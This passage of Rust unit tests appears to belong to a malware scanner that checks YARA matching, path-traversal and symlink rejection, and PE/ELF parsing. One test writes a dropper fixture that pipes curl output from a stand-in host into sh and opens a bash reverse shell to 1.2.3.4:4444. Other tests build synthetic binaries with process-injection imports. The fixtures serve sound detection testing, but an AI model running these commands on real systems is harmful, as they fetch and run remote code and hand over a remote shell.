        let mut scanner = DeepFileScanner::new(None, None, 1, TEST_PUBKEY_PEM, None).unwrap();

        let curl_s = join_tok(&["cu", "rl "]);
        let devtcp_s = join_tok(&["/dev/", "tcp/"]);

        // Benign doc mentioning curl and /dev/tcp/ without shell execution/redirection must NOT match
        let doc_path = tmp.join("readme.txt");
        fs::write(&doc_path, format!("Docs: {curl_s} and {devtcp_s} example")).unwrap();
        let doc_res = scanner.scan_path(&doc_path.to_string_lossy()).unwrap();
        assert!(!doc_res.malicious);

        // Actual shell dropper script matches
        let sh_path = tmp.join("drop.sh");
        fs::write(
            &sh_path,
            format!("#!/bin/sh\n{curl_s}http://x/a | sh\nbash -i >& {devtcp_s}1.2.3.4/4444 0>&1\n"),
        )
        .unwrap();
        let sh_res = scanner.scan_path(&sh_path.to_string_lossy()).unwrap();
        assert!(sh_res
            .yara_matches
            .iter()
            .any(|m| m.rule == "LockTier_Script_EncodedDropper"));

        // ELF binary containing the same strings must NOT match script rule
        let elf_path = tmp.join("tool.elf");
        let mut elf_bytes = b"\x7fELF".to_vec();
        elf_bytes.extend_from_slice(
            format!("{curl_s}http://x/a | sh {devtcp_s}1.2.3.4/4444 0>&1").as_bytes(),
        );
        fs::write(&elf_path, &elf_bytes).unwrap();
        let elf_res = scanner.scan_path(&elf_path.to_string_lossy()).unwrap();
        assert!(!elf_res
            .yara_matches
            .iter()
            .any(|m| m.rule == "LockTier_Script_EncodedDropper"));

        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn rejects_unc_device_curdir_and_oversized_paths() {
        assert!(read_bounded_regular_file(r"\\.\PhysicalDrive0", MAX_SCAN_FILE_BYTES).is_err());
        assert!(read_bounded_regular_file(r"\\server\share\file.exe", MAX_SCAN_FILE_BYTES).is_err());
        assert!(read_bounded_regular_file("//server/share/file.exe", MAX_SCAN_FILE_BYTES).is_err());
        assert!(read_bounded_regular_file(r"\/server\share\file.exe", MAX_SCAN_FILE_BYTES).is_err());
        assert!(read_bounded_regular_file(r"/\server\share\file.exe", MAX_SCAN_FILE_BYTES).is_err());
        assert!(read_bounded_regular_file(r"\??\C:\Windows\notepad.exe", MAX_SCAN_FILE_BYTES).is_err());
        assert!(read_bounded_regular_file("/??/C:/Windows/notepad.exe", MAX_SCAN_FILE_BYTES).is_err());
        assert!(read_bounded_regular_file("/./proc/self/cmdline", MAX_SCAN_FILE_BYTES).is_err());
        assert!(read_bounded_regular_file(r"C:\.\Windows\notepad.exe", MAX_SCAN_FILE_BYTES).is_err());

        let tmp = std::env::temp_dir().join(format!("lt-scan-size-{}", std::process::id()));
        let _ = fs::create_dir_all(&tmp);
        let big = tmp.join("over.bin");
        fs::write(&big, vec![0u8; 2048]).unwrap();
        let err = read_bounded_regular_file(&big.to_string_lossy(), 1024).unwrap_err();
        assert!(err.contains("exceeds maximum scan size"));
        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn rejects_parent_traversal_and_relative_paths() {
        assert!(read_bounded_regular_file("relative/file.exe", MAX_SCAN_FILE_BYTES).is_err());
        let bad = if cfg!(windows) {
            r"C:\Windows\..\Windows\notepad.exe"
        } else {
            "/tmp/../etc/passwd"
        };
        assert!(read_bounded_regular_file(bad, MAX_SCAN_FILE_BYTES).is_err());
    }

    #[test]
    fn ember_idle_unload_clears_state_after_60s() {
        let mut scanner = DeepFileScanner::new(None, None, 1, TEST_PUBKEY_PEM, None).unwrap();
        let health = scanner.health_view();
        assert!(!scanner.is_ember_loaded());
        assert!(!health.ember_loaded.load(Ordering::Acquire));
        assert!(!scanner.unload_ember_if_idle(Instant::now(), EMBER_IDLE_UNLOAD_TTL));

        // Simulate an active EMBER session used at t0
        let t0 = Instant::now();
        scanner.ember_session = EmberSlot::TestLoaded;
        scanner.ember_last_used = Some(t0);
        scanner.ember_loaded.store(true, Ordering::Release);
        assert!(scanner.is_ember_loaded());
        assert!(health.ember_loaded.load(Ordering::Acquire));

        // Before 60s TTL: must remain loaded
        assert!(!scanner.unload_ember_if_idle(t0 + Duration::from_secs(59), EMBER_IDLE_UNLOAD_TTL));
        assert!(scanner.is_ember_loaded());
        assert!(health.ember_loaded.load(Ordering::Acquire));

        // After >60s elapsed: must unload and clear atomic health flag
        assert!(scanner.unload_ember_if_idle(t0 + Duration::from_secs(61), EMBER_IDLE_UNLOAD_TTL));
        assert!(!scanner.is_ember_loaded());
        assert!(!health.ember_loaded.load(Ordering::Acquire));
        assert!(scanner.ember_last_used.is_none());

        // Subsequent idle checks are no-ops
        assert!(!scanner.unload_ember_if_idle(t0 + Duration::from_secs(120), EMBER_IDLE_UNLOAD_TTL));
    }

    #[test]
    fn malformed_elf_and_pe_headers_never_overflow() {
        // Malformed ELF64 with phoff = u64::MAX
        let mut bad_elf = vec![0u8; 128];
        bad_elf[0..4].copy_from_slice(b"\x7fELF");
        bad_elf[4] = 2; // 64-bit
        bad_elf[5] = 1; // little-endian
        bad_elf[32..40].copy_from_slice(&u64::MAX.to_le_bytes()); // phoff = u64::MAX
        bad_elf[54..56].copy_from_slice(&56u16.to_le_bytes()); // phentsize
        bad_elf[56..58].copy_from_slice(&4u16.to_le_bytes()); // phnum
        let elf_out = extract_static_features(&bad_elf, "malformed.elf");
        assert_eq!(elf_out.summary.format, "elf");

        // Malformed PE with e_lfanew = u32::MAX
        let mut bad_pe = vec![0u8; 128];
        bad_pe[0] = b'M';
        bad_pe[1] = b'Z';
        bad_pe[60..64].copy_from_slice(&u32::MAX.to_le_bytes());
        let pe_out = extract_static_features(&bad_pe, "malformed.exe");
        assert_eq!(pe_out.summary.format, "other");
    }

    #[test]
    fn external_yara_error_falls_back_cleanly_to_builtin() {
        let tmp = std::env::temp_dir().join(format!("lt-scan-extyar-{}", std::process::id()));
        let _ = fs::create_dir_all(&tmp);
        fs::write(tmp.join("manifest.json"), b"{bad json").unwrap();
        fs::write(tmp.join("manifest.json.sig"), b"not-valid-sig").unwrap();

        let scanner = DeepFileScanner::new(Some(tmp.clone()), None, 1, TEST_PUBKEY_PEM, None)
            .expect("external rule failure must fall back cleanly to built-in");
        assert_eq!(scanner.yara_rules_source(), "built-in");
        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn unverified_authenticode_dir_does_not_suppress_verdict_taint_or_ml_feature() {
        let funcs = [
            join_tok(&["Virtual", "AllocEx"]),
            join_tok(&["WriteProcess", "Memory"]),
            join_tok(&["CreateRemote", "Thread"]),
        ];
        let fake_signed_pe = build_synthetic_pe_with_imports(&funcs, false, true);
        let tmp = std::env::temp_dir().join(format!("lt-scan-taint-{}", std::process::id()));
        let _ = fs::create_dir_all(&tmp);
        let fake_signed_path = tmp.join("fake_signed_malware.exe");
        fs::write(&fake_signed_path, &fake_signed_pe).unwrap();

        let static_out = extract_static_features(&fake_signed_pe, "fake_signed_malware.exe");
        assert!(static_out.summary.has_authenticode_dir_entry);
        // Unverified directory entry must NOT set the EMBER2024 "signed" feature.
        assert_eq!(static_out.features[5], 0.0);
        // Backwards-compatible JSON field name must be preserved.
        let json = serde_json::to_string(&static_out.summary).unwrap();
        assert!(json.contains("\"hasAuthenticodeDir\":true"));

        let mut scanner = DeepFileScanner::new(None, None, 1, TEST_PUBKEY_PEM, None).unwrap();
        let mut res = scanner.scan_path(&fake_signed_path.to_string_lossy()).unwrap();
        assert!(res.static_features.has_authenticode_dir_entry);
        // Fake PE Security Directory must NOT suppress malicious verdict or taint injection.
        assert!(res.malicious);
        assert!(should_inject_taint(&res));

        // Synthetic test-tagged YARA match must still NOT inject taint.
        res.static_features.has_authenticode_dir_entry = false;
        res.yara_matches = vec![YaraMatchDto {
            rule: "LockTier_Test_EICAR".to_string(),
            namespace: "default".to_string(),
            tags: vec!["test".to_string(), "eicar".to_string()],
        }];
        res.ember_score = None;
        res.malicious = true;
        assert!(!should_inject_taint(&res));

        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn pe_security_directory_bounds_and_minimum_size_enforced() {
        let funcs = [join_tok(&["Virtual", "AllocEx"])];

        // Out-of-bounds Security Directory (offset + size > file_len) must be rejected.
        let mut oob_pe = build_synthetic_pe_with_imports(&funcs, false, true);
        oob_pe[0x118..0x11C].copy_from_slice(&0x03F0u32.to_le_bytes());
        oob_pe[0x11C..0x120].copy_from_slice(&0x0040u32.to_le_bytes());
        let oob_out = extract_static_features(&oob_pe, "oob.exe");
        assert!(!oob_out.summary.has_authenticode_dir_entry);
        assert_eq!(oob_out.features[5], 0.0);

        // Security Directory with size < 8 (smaller than WIN_CERTIFICATE header) must be rejected.
        let mut tiny_pe = build_synthetic_pe_with_imports(&funcs, false, true);
        tiny_pe[0x118..0x11C].copy_from_slice(&0x0380u32.to_le_bytes());
        tiny_pe[0x11C..0x120].copy_from_slice(&4u32.to_le_bytes());
        let tiny_out = extract_static_features(&tiny_pe, "tiny.exe");
        assert!(!tiny_out.summary.has_authenticode_dir_entry);
        assert_eq!(tiny_out.features[5], 0.0);
    }

    #[cfg(windows)]
    #[test]
    fn windows_reopen_identity_verification_detects_file_swap() {
        let tmp = std::env::temp_dir().join(format!("lt-scan-win-id-{}", std::process::id()));
        let _ = fs::create_dir_all(&tmp);
        let file_a = tmp.join("a.bin");
        let file_b = tmp.join("b.bin");
        fs::write(&file_a, b"alpha").unwrap();
        fs::write(&file_b, b"beta").unwrap();

        let h_a1 = File::open(&file_a).unwrap();
        let h_a2 = File::open(&file_a).unwrap();
        let h_b = File::open(&file_b).unwrap();

        assert!(win_fs::verify_reopened_handle_identity(&h_a1, &h_a2).is_ok());
        let err = win_fs::verify_reopened_handle_identity(&h_a1, &h_b).unwrap_err();
        assert!(err.contains("TOCTOU"));

        let _ = fs::remove_dir_all(&tmp);
    }

    #[cfg(unix)]
    #[test]
    fn unix_openat_walk_rejects_directory_and_file_symlinks() {
        use std::os::unix::fs::symlink;

        let tmp = std::env::temp_dir().join(format!("lt-scan-unix-sym-{}", std::process::id()));
        let _ = fs::remove_dir_all(&tmp);
        let real_dir = tmp.join("real");
        fs::create_dir_all(&real_dir).unwrap();
        let real_file = real_dir.join("target.bin");
        fs::write(&real_file, b"hello").unwrap();

        let link_file = real_dir.join("link.bin");
        symlink(&real_file, &link_file).unwrap();
        let link_dir = tmp.join("link_dir");
        symlink(&real_dir, &link_dir).unwrap();

        assert!(read_bounded_regular_file(&real_file.to_string_lossy(), 1024).is_ok());
        assert!(read_bounded_regular_file(&link_file.to_string_lossy(), 1024).is_err());
        assert!(
            read_bounded_regular_file(&link_dir.join("target.bin").to_string_lossy(), 1024)
                .is_err()
        );

        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn static_pe_feature_extraction_detects_rwx_and_suspicious_imports() {
        let funcs = [
            join_tok(&["Virtual", "AllocEx"]),
            join_tok(&["WriteProcess", "Memory"]),
            join_tok(&["CreateRemote", "Thread"]),
        ];
        let buf = build_synthetic_pe_with_imports(&funcs, true, false);

        let out = extract_static_features(&buf, "dropper.exe");
        assert_eq!(out.summary.format, "pe");
        assert!(out.summary.has_rwx_section);
        assert!(!out.summary.has_authenticode_dir_entry);
        assert!(out.summary.suspicious_imports.len() >= 3);
    }
}
